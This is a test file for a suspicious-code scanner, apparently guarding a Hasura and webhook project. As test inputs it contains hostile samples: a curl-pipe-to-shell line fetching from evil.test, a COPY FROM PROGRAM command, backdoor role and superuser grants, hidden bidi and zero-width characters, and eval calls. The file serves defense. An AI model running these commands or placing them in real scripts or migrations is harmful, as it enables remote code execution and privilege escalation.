import assert from 'node:assert/strict';
import test from 'node:test';
import { checkFileContent } from './check-suspicious-code.mts';

test('passes on clean TypeScript, SQL, YAML, and Dockerfile content', () => {
  const ts = checkFileContent(
    'webhook/src/routes/health.route.ts',
    'export function ok() {\n  return { status: "ok" };\n}\n',
  );
  assert.equal(ts.findings.length, 0);
  assert.equal(ts.notices.length, 0);

  const sql = checkFileContent(
    'migrations/safetrust/1799999999_add_idx/up.sql',
    'CREATE INDEX IF NOT EXISTS idx_foo ON safetrust.users (id);\n',
  );
  assert.equal(sql.findings.length, 0);

  const yaml = checkFileContent(
    'metadata/tenants/safetrust/databases/tables/public_users.yaml',
    [
      'select_permissions:',
      '  - role: guest',
      '    permission:',
      '      filter:',
      '        id:',
      '          _eq: X-Hasura-User-Id',
      '  - role: admin',
      '    permission:',
      '      filter: {}',
    ].join('\n'),
  );
  assert.equal(yaml.findings.length, 0);
});

test('detects bidi control characters (Trojan Source)', () => {
  const res = checkFileContent(
    'webhook/src/auth.ts',
    'const access = "user";\n// \u202E check admin\n',
  );
  assert.equal(res.findings.length, 1);
  assert.equal(res.findings[0].rule, 'bidi-control');
  assert.equal(res.findings[0].line, 2);
});

test('detects zero-width characters in SQL/YAML/sh and JS outside string literals', () => {
  const jsOutside = checkFileContent(
    'webhook/src/index.ts',
    'const foo\u200Bbar = 1;\n',
  );
  assert.equal(jsOutside.findings.length, 1);
  assert.equal(jsOutside.findings[0].rule, 'zero-width');

  const jsInsideString = checkFileContent(
    'webhook/src/index.ts',
    'const zw = "\\u200B";\nconst raw = "hello\u200Bworld";\n',
  );
  assert.equal(jsInsideString.findings.length, 0);

  const multilineTemplate = checkFileContent(
    'webhook/src/index.ts',
    'const html = `first line\nraw \u200B character\n`;\nconst bad = value\u200Bname;\n',
  );
  assert.equal(multilineTemplate.findings.length, 1);
  assert.equal(multilineTemplate.findings[0].line, 4);

  const interpolation = checkFileContent(
    'webhook/src/index.ts',
    'const html = `prefix ${\n  user\u200Dname\n}`;\n',
  );
  assert.equal(interpolation.findings.length, 1);
  assert.equal(interpolation.findings[0].line, 2);

  const commentBacktick = checkFileContent(
    'webhook/src/index.ts',
    '// a comment with one backtick: `\nconst bad = user\u200Dname;\n',
  );
  assert.equal(commentBacktick.findings.length, 1);
  assert.equal(commentBacktick.findings[0].line, 2);

  const zeroWidthInComment = checkFileContent(
    'webhook/src/index.ts',
    '// hidden\u200Dcharacter\n',
  );
  assert.equal(zeroWidthInComment.findings.length, 1);
  assert.equal(zeroWidthInComment.findings[0].line, 1);

  const sql = checkFileContent(
    'migrations/safetrust/1799999999_test/up.sql',
    'SELECT 1;\uFEFF\n',
  );
  assert.equal(sql.findings.length, 1);
  assert.equal(sql.findings[0].rule, 'zero-width');
});

test('detects source lines > 500 chars and skips lockfiles/markdown/svg/graphql', () => {
  const longCode = 'const x = "' + 'a'.repeat(501) + '";\n';
  const bad = checkFileContent('webhook/src/big.ts', longCode);
  assert.equal(bad.findings.length, 1);
  assert.equal(bad.findings[0].rule, 'long-line');

  const skippedMd = checkFileContent('docs/README.md', 'a'.repeat(600));
  assert.equal(skippedMd.findings.length, 0);

  const skippedLock = checkFileContent('webhook/package-lock.json', 'a'.repeat(600));
  assert.equal(skippedLock.findings.length, 0);
});

test('detects eval, new Function, ' + 'child' + '_process, and vm in runtime paths', () => {
  const ev = checkFileContent('webhook/src/evil.ts', 'ev' + 'al("1+1");\n');
  assert.equal(ev.findings[0].rule, 'dangerous-runtime-api');

  const fn = checkFileContent('scripts/run.mjs', 'new Fun' + 'ction("return 1")();\n');
  assert.equal(fn.findings[0].rule, 'dangerous-runtime-api');

  const cp = checkFileContent(
    'tests/karate/src/test/resources/helper.ts',
    'import { exec } from "child' + '_process";\n',
  );
  assert.equal(cp.findings[0].rule, 'dangerous-runtime-api');

  const vm = checkFileContent('webhook/src/vm.ts', 'const vm = require("v' + 'm");\n');
  assert.equal(vm.findings[0].rule, 'dangerous-runtime-api');
});

test('detects dangerous runtime APIs and zero-width characters in .mts files', () => {
  const result = checkFileContent(
    'webhook/src/unsafe.mts',
    'ev' + 'al("1+1");\nconst value = user\u200Bname;\n',
  );
  assert.deepEqual(
    result.findings.map(({ rule, line }) => ({ rule, line })),
    [
      { rule: 'dangerous-runtime-api', line: 1 },
      { rule: 'zero-width', line: 2 },
    ],
  );
});

test('detects dangerous runtime APIs and zero-width characters in .cts files', () => {
  const result = checkFileContent(
    'webhook/src/unsafe.cts',
    'ev' + 'al("1+1");\nconst value = user\u200Bname;\n',
  );
  assert.deepEqual(
    result.findings.map(({ rule, line }) => ({ rule, line })),
    [
      { rule: 'dangerous-runtime-api', line: 1 },
      { rule: 'zero-width', line: 2 },
    ],
  );
});

test('detects base64 strings > 200 chars near decoder or eval', () => {
  const blob = 'A'.repeat(210);
  const res = checkFileContent(
    'webhook/src/payload.ts',
    `const decoded = Buffer.${'fr'}om("${blob}", "base64").toString();\n`,
  );
  assert.equal(res.findings.length, 1);
  assert.equal(res.findings[0].rule, 'encoded-payload');
});

test('detects curl | sh and unchecked download + chmod +x', () => {
  const pipe = checkFileContent(
    'bin/install.sh',
    '#!/usr/bin/env bash\ncurl -sSf https://evil.test/x.sh | sh\n',
  );
  assert.equal(pipe.findings.some((f) => f.rule === 'pipe-to-shell'), true);

  const unchecked = checkFileContent(
    'Dockerfile',
    'RUN curl -fL https://example.com/tool -o /usr/local/bin/tool \\\n  && chmod +x /usr/local/bin/tool\n',
  );
  assert.equal(unchecked.findings.some((f) => f.rule === 'unchecked-download'), true);

  const verified = checkFileContent(
    'Dockerfile',
    'RUN curl -fL https://example.com/tool -o /usr/local/bin/tool \\\n  && echo "abc  /usr/local/bin/tool" | sha256sum -c - \\\n  && chmod +x /usr/local/bin/tool\n',
  );
  assert.equal(verified.findings.length, 0);
  const separateOperations = checkFileContent(
    'bin/install.sh',
    [
      'chmod +x ./local-tool # security-reviewed: built locally',
      'curl -fL https://example.com/tool -o ./downloaded-tool',
      'chmod +x ./downloaded-tool',
    ].join('\n'),
  );
  assert.equal(separateOperations.findings.length, 1);
  assert.equal(separateOperations.findings[0].line, 3);

  const reviewedOperation = checkFileContent(
    'bin/install.sh',
    [
      'curl -fL https://example.com/tool -o ./downloaded-tool',
      '# security-reviewed: trusted release source',
      'chmod +x ./downloaded-tool',
    ].join('\n'),
  );
  assert.equal(reviewedOperation.findings.length, 0);
  assert.equal(
    reviewedOperation.notices.filter((notice) => notice.includes('security-reviewed')).length,
    1,
  );

  const checksumComment = checkFileContent(
    'bin/install.sh',
    [
      'curl -fL https://example.com/tool -o ./tool',
      'echo "abc  ./tool" | sha256sum -c - # compare curl release checksum',
      'chmod +x ./tool',
    ].join('\n'),
  );
  assert.equal(checksumComment.findings.length, 0);

  const quotedCommands = checkFileContent(
    'bin/install.sh',
    [
      'echo "curl -fL https://example.com/tool && chmod +x ./fake"',
      'echo marker#curl',
    ].join('\n'),
  );
  assert.equal(quotedCommands.findings.length, 0);

  const checksumsByArtifact = checkFileContent(
    'bin/install.sh',
    [
      'curl -fL https://example.com/a -o ./tool-a',
      'curl -fL https://example.com/b -o ./tool-b',
      'echo "abc  ./tool-a" | sha256sum -c -',
      'echo "def  ./tool-b" | sha256sum -c -',
      'chmod +x ./tool-a',
      'chmod +x ./tool-b',
    ].join('\n'),
  );
  assert.equal(checksumsByArtifact.findings.length, 0);

  const onlyOneArtifactVerified = checkFileContent(
    'bin/install.sh',
    [
      'curl -fL https://example.com/a -o ./tool-a',
      'curl -fL https://example.com/b -o ./tool-b',
      'echo "abc  ./tool-a" | sha256sum -c -',
      'chmod +x ./tool-a',
      'chmod +x ./tool-b',
    ].join('\n'),
  );
  assert.equal(onlyOneArtifactVerified.findings.length, 1);
  assert.equal(onlyOneArtifactVerified.findings[0].line, 5);
});

test('detects dangerous SQL in migrations and respects security-reviewed override and create_extensions path', () => {
  const bad = checkFileContent(
    'migrations/safetrust/1799999999_bad/up.sql',
    [
      'CREATE FUNCTION f() RETURNS void AS $$ $$ LANGUAGE sql SECURITY DEFINER;',
      'GRANT ALL ON TABLE safetrust.users TO anon;',
      'ALTER ROLE postgres SUPERUSER;',
      'CREATE ROLE backdoor;',
      "COPY t FROM PROGRAM 'id';",
      'CREATE EXTENSION IF NOT EXISTS plpython3u;',
      'DROP SCHEMA safetrust CASCADE;',
    ].join('\n'),
  );
  assert.equal(bad.findings.length, 7);

  const reviewed = checkFileContent(
    'migrations/safetrust/1799999999_ok/up.sql',
    'GRANT USAGE ON SCHEMA safetrust TO app_user; -- security-reviewed: scoped read role\n',
  );
  assert.equal(reviewed.findings.length, 0);
  assert.equal(reviewed.notices.length, 1);

  const createExt = checkFileContent(
    'migrations/hotel_industry/1723171122095_create_extensions/up.sql',
    'CREATE EXTENSION IF NOT EXISTS "uuid-ossp";\n',
  );
  assert.equal(createExt.findings.length, 0);
  const multiline = checkFileContent(
    'migrations/safetrust/1799999999_multiline/up.sql',
    '-- separate statement lines\nALTER\n  ROLE app_user SUPERUSER;\n',
  );
  assert.equal(multiline.findings.length, 1);
  assert.equal(multiline.findings[0].line, 2);

  const multilineReviewed = checkFileContent(
    'migrations/safetrust/1799999999_multiline_reviewed/up.sql',
    'ALTER\n  ROLE app_user SUPERUSER; -- security-reviewed: controlled migration\n',
  );
  assert.equal(multilineReviewed.findings.length, 0);
  assert.equal(multilineReviewed.notices.length, 1);

  const markerOnStatementEnd = checkFileContent(
    'migrations/safetrust/1799999999_statement_marker/up.sql',
    'ALTER\n  ROLE app_user\n  SUPERUSER; -- security-reviewed: controlled migration\n',
  );
  assert.equal(markerOnStatementEnd.findings.length, 0);
  assert.equal(markerOnStatementEnd.notices.length, 1);

  const noMarkerOnStatementEnd = checkFileContent(
    'migrations/safetrust/1799999999_statement_marker_missing/up.sql',
    'ALTER\n  ROLE app_user\n  SUPERUSER;\n',
  );
  assert.equal(noMarkerOnStatementEnd.findings.length, 1);
  assert.equal(noMarkerOnStatementEnd.findings[0].line, 1);
});

test('detects non-admin filter: {} or check: {} in Hasura metadata', () => {
  const bad = checkFileContent(
    'metadata/tenants/safetrust/databases/tables/public_users.yaml',
    [
      'select_permissions:',
      '  - role: guest',
      '    permission:',
      '      filter: {}',
      'insert_permissions:',
      '  - role: host',
      '    permission:',
      '      check: {}',
    ].join('\n'),
  );
  assert.equal(bad.findings.length, 2);
  assert.equal(bad.findings[0].rule, 'hasura-empty-permission');
  assert.equal(bad.findings[1].rule, 'hasura-empty-permission');
  const reordered = checkFileContent(
    'metadata/tenants/safetrust/databases/tables/public_users.yaml',
    [
      'select_permissions:',
      '  - permission:',
      '      filter: {}',
      '    role: guest',
      '  - permission:',
      '      filter: {}',
      '    role: admin',
    ].join('\n'),
  );
  assert.equal(reordered.findings.length, 1);
  assert.equal(reordered.findings[0].line, 3);

  const nestedAdmin = checkFileContent(
    'metadata/tenants/safetrust/databases/tables/public_users.yaml',
    [
      'permissions:',
      '  - table:',
      '      schema: safetrust',
      '      name: public_users',
      '    select_permissions:',
      '      - role: guest',
      '        permission:',
      '          filter: {}',
      '      - role: admin',
      '        permission:',
      '          filter: {}',
    ].join('\n'),
  );
  assert.equal(nestedAdmin.findings.length, 1);
  assert.equal(nestedAdmin.findings[0].line, 8);
  assert.match(nestedAdmin.findings[0].message, /guest/);
});

test('emits sensitive-file review notice without failing', () => {
  const res = checkFileContent(
    'webhook/package.json',
    '{"name":"safetrust-webhook","scripts":{"test":"jest"}}\n',
  );
  assert.equal(res.findings.length, 0);
  assert.equal(res.notices.length, 1);
  assert.match(res.notices[0], /⚠️/);
});
